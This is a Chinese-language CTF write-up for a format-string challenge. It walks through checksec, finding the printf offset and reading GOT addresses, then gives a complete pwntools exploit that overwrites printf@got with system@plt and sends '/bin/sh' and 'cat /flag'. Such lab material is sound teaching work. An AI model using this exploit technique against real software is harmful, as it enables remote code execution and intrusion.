# banner 题解

这题是格式化字符串，而且运气不错——改完 GOT 之后程序还会再 `printf` 一次，第二次输入直接就是命令。

```
$ checksec --file=banner
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

Partial RELRO，GOT 可写；No PIE，地址固定。就这两个条件，基本就是冲着 GOT 去的。这题没 strip，`main`、`read_input` 这些名字都在。

跑一下：

```
ADCTF 横幅生成器 v0.4
现场横幅，标题里可以写 %s 这类占位符。

横幅标题：
> 秋招宣讲

秋招宣讲
（标题渲染完成。）
署名：
> 计算机协会
计算机协会
横幅已生成，挂到签到处。
```

标题和署名都会原样渲染出来。

![checksec](images/01-checksec.png)

*图 1*

在标题里写 `%p.%p.%p`：

```
横幅标题：
> %p.%p.%p
0x7ffc1234.0x100.0x7f...
```

数字出来了。Ghidra 里 `main` 是这样：

![main](images/02-main-ghidra.png)

*图 2：Ghidra 里 main，两次 printf 都直接拿用户输入当格式串*

两次 `printf` 都直接拿用户输入当格式化字符串，后面没有参数，于是顺着栈往上读。`%p` 读，`%n` 写。

偏移是 38：发一串 `%1$p` 到 `%40$p`，前面放 8 个 `A`，`%38$p` 正好读回 `0x4141414141414141`，也就是缓冲区开头的 8 个字节对应 `%38$n`。

![offset](images/03-offset.png)

*图 3：%38$p 就是我们填的 8 个 A*

程序里 `printf` 和 `system` 都有，用 gdb 直接问地址：

```
pwndbg> p printf
$1 = {<text variable, no debug info>} 0x401050 <printf@plt>
pwndbg> p system
$2 = {<text variable, no debug info>} 0x401040 <system@plt>
```

GOT 表里 `printf` 的位置也能直接看：

```
pwndbg> got
[0x404008] system@GLIBC_2.2.5 -> 0x401046 (system@plt+6)
[0x404010] printf@GLIBC_2.2.5 -> 0x401056 (printf@plt+6)
[0x404018] read@GLIBC_2.2.5   -> 0x401066 (read@plt+6)
```

把 `printf@got`（`0x404010`）写成 `system@plt`（`0x401040`），第二次 `printf(sign)` 就成了 `system(sign)`。

程序里有个没人调用的函数，只执行 `system("true")`，它唯一的作用就是让二进制链上 `system@plt`。跳过去只会执行 `true`，没 shell。

![got](images/04-got.png)

*图 4：printf@got 和 system@plt*

要写 `0x404010 = 0x401040`，也就是 `40 10 40 00 00 00 00 00`：低 2 字节 `0x1040` = 4160，高 2 字节 `0x0040` = 64。`%hn` 一次写 2 字节，按顺序写两段就行，pwntools 一行：

```python
payload = fmtstr_payload(38, {0x404010: 0x401040})
```

完整 exp：

```python
#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./banner')

PRINTF_GOT = 0x404010
SYSTEM_PLT = 0x401040
OFFSET = 38

p.recvuntil('横幅标题：'.encode())
p.sendline(fmtstr_payload(OFFSET, {PRINTF_GOT: SYSTEM_PLT}))

# 署名处的 printf 已经变成 system
p.recvuntil('署名：'.encode())
p.sendline(b'/bin/sh')
sleep(0.3)
p.sendline(b'cat /flag')

print(p.recvall(timeout=3).decode(errors='replace'), end='')
```

第一次输入负责写 GOT，第二次输入就是 `system` 的参数。

跑一下：

```
$ python3 solve.py
[+] Starting local process './banner'
...
flag{local_test_flag}
```

![getshell](images/05-getshell.png)

*图 5：改完 GOT 后在署名里发 /bin/sh*
